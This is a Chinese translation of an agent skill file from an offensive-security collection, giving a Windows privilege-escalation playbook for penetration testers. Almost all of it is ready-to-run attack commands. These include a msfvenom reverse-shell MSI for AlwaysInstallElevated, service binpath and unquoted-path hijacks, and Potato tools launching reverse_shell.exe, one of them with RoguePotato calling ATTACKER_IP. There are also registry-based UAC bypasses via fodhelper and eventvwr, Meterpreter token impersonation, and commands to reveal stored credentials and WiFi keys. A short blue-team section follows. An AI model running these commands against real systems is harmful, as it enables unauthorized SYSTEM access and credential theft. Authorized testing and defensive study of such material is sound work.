---
name: windows-privilege-escalation
title: Windows 权限提升
description: 利用服务配置错误、未加引号的服务路径、令牌操纵、注册表漏洞与内核漏洞，在 Windows 系统上将普通用户权限提升至 SYSTEM/Administrator。在获得 Windows 主机初始访问权后的渗透测试中使用本技能。涵盖使用 WinPEAS、PowerUp 的自动化枚举、手工技术、UAC 绕过以及 potato 攻击。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [privilege-escalation, windows-privesc, winpeas, potato-attack, uac-bypass, unquoted-service-path, token-impersonation, pentest]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/windows-privilege-escalation/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Windows 权限提升

## 使用场景
- 在获得 Windows 系统的初始访问权（普通用户 shell）之后
- 在从低权限用户或服务账户提升至 SYSTEM/Admin 时
- 在后渗透阶段需要更高权限时

## 前置条件
- 对目标系统的 shell 访问权限（用户或受限权限）
- 适用于目标操作系统的枚举工具（LinPEAS、WinPEAS 等）
- 理解目标操作系统的权限模型与常见配置错误
- 能够在目标上传输文件或编译工具

## 工作流程

### 阶段 1：自动化枚举

```powershell
# WinPEAS — 全面的自动化枚举
.\winPEASx64.exe

# PowerUp（PowerShell）
Import-Module .\PowerUp.ps1
Invoke-AllChecks | Out-File -Encoding ASCII powerup.txt

# Seatbelt（C# — 以安全为重点的枚举）
.\Seatbelt.exe -group=all

# 系统信息
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

### 阶段 2：快速见效的检查

```powershell
# 检查当前权限
whoami /priv
whoami /groups

# 用于提权的关键权限：
# SeImpersonatePrivilege → Potato 攻击（SYSTEM）
# SeAssignPrimaryTokenPrivilege → 令牌操纵
# SeBackupPrivilege → 读取任意文件（SAM/SYSTEM）
# SeRestorePrivilege → 写入任意文件
# SeDebugPrivilege → 注入任意进程
# SeTakeOwnershipPrivilege → 取得任意对象的所有权

# 检查存储的凭据
cmdkey /list
# 若发现：runas /savecred /user:admin cmd.exe

# 检查 AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# 如果两者均为 1：msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f msi > shell.msi
# msiexec /quiet /qn /i shell.msi

# 检查无人值守安装文件
dir /s /b C:\unattend.xml C:\sysprep.inf C:\autounattend.xml 2>nul
type C:\Windows\Panther\Unattend.xml

# 检查保存的 WiFi 密码
netsh wlan show profiles
netsh wlan show profile name="WiFiName" key=clear
```

### 阶段 3：服务漏洞利用

```powershell
# 未加引号的服务路径
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"
# 如果路径为：C:\Program Files\My App\service.exe（含空格且未加引号）
# 将恶意 exe 放置在：C:\Program.exe 或 C:\Program Files\My.exe

# 服务权限过弱
# 检查你是否能修改服务配置
sc qc "ServiceName"
accesschk.exe /accepteula -uwcqv "Users" *
# 如果拥有 SERVICE_CHANGE_CONFIG：sc config ServiceName binpath= "C:\evil.exe"

# 可写的服务二进制文件
icacls "C:\path\to\service.exe"
# 如果可写：替换为恶意二进制文件

# 服务中的 DLL 劫持
# 如果服务从可写目录加载 DLL
# 使用 Process Monitor 查找缺失的 DLL
```

### 阶段 4：Potato 攻击（SeImpersonatePrivilege）

```powershell
# 检查是否存在 SeImpersonatePrivilege
whoami /priv | findstr "SeImpersonate"

# GodPotato（适用于 Windows 10/11、Server 2016-2022）
.\GodPotato-NET4.exe -cmd "C:\reverse_shell.exe"

# PrintSpoofer（Windows 10、Server 2016/2019）
.\PrintSpoofer.exe -c "C:\reverse_shell.exe"
.\PrintSpoofer.exe -i -c powershell.exe

# JuicyPotato（Windows 7-10、Server 2008-2019）
.\JuicyPotato.exe -l 1337 -p C:\reverse_shell.exe -t *

# Sweet Potato
.\SweetPotato.exe -p C:\reverse_shell.exe

# RoguePotato（Server 2019+）
.\RoguePotato.exe -r ATTACKER_IP -e "C:\reverse_shell.exe" -l 9999
```

### 阶段 5：UAC 绕过

```powershell
# 检查 UAC 级别
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
# 0 = 不提示，2 = 提示同意，5 = 默认（对非 Windows 二进制文件提示）

# Fodhelper UAC 绕过（Windows 10）
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f
fodhelper.exe

# EventViewer UAC 绕过
reg add HKCU\Software\Classes\mscfile\Shell\Open\command /d "cmd.exe" /f
eventvwr.exe

# ComputerDefaults UAC 绕过
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f
computerdefaults.exe

# UACME — 全面的 UAC 绕过工具
# https://github.com/hfiref0x/UACME
```

### 阶段 6：令牌操纵

```powershell
# 拥有 SeDebugPrivilege 时 — 注入 SYSTEM 进程
# 迁移到 SYSTEM 进程（winlogon、lsass）
# 在 Meterpreter 中：migrate <PID>

# Incognito — 令牌冒充
# 在 Meterpreter 中：
load incognito
list_tokens -u
impersonate_token "NT AUTHORITY\SYSTEM"

# 使用窃取的令牌创建进程
# 使用 PowerShell 与 Win32 API
.\TokenManipulation.exe -method:createprocess -pid:SYSTEM_PID
```

## 🔵 蓝队检测
- **服务监控**：对服务二进制文件/配置变更发出告警
- **UAC 强制**：将 UAC 设置为“始终通知”
- **权限审计**：对 SeImpersonate/SeDebug 权限的使用发出告警
- **LAPS**：部署以防止本地管理员密码复用
- **应用白名单**：阻止未授权的可执行文件
- **补丁管理**：保持 Windows 与服务的更新

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| SeImpersonatePrivilege | 允许冒充任意令牌——Potato 攻击的利用向量 |
| 未加引号的服务路径 | Windows 路径解析缺陷，允许植入二进制文件 |
| UAC 绕过 | 规避用户账户控制提示 |
| 令牌操纵 | 从进程中窃取/复制安全令牌 |
| AlwaysInstallElevated | MSI 包以 SYSTEM 权限安装 |
| DLL 劫持 | 通过应用搜索顺序加载恶意 DLL |

## 输出格式
```
Windows 权限提升报告
=====================================
初始访问：IIS AppPool\DefaultAppPool（服务账户）
目标：Windows Server 2019（Build 17763）
方法：PrintSpoofer（SeImpersonatePrivilege 滥用）

提权路径：
  IIS AppPool → SeImpersonatePrivilege → PrintSpoofer → NT AUTHORITY\SYSTEM

证据：
  C:\> whoami /priv
  SeImpersonatePrivilege    Enabled
  
  C:\> .\PrintSpoofer.exe -i -c "whoami"
  NT AUTHORITY\SYSTEM
```

## 🛡️ 修复与缓解策略
- **输入校验：** 对所有输入进行净化与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- HackTricks: [Windows Privilege Escalation](https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation)
- PayloadsAllTheThings: [Windows PrivEsc](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- WinPEAS: [GitHub](https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS)
- LOLBAS: [Living Off The Land Binaries](https://lolbas-project.github.io/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/windows-privilege-escalation/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
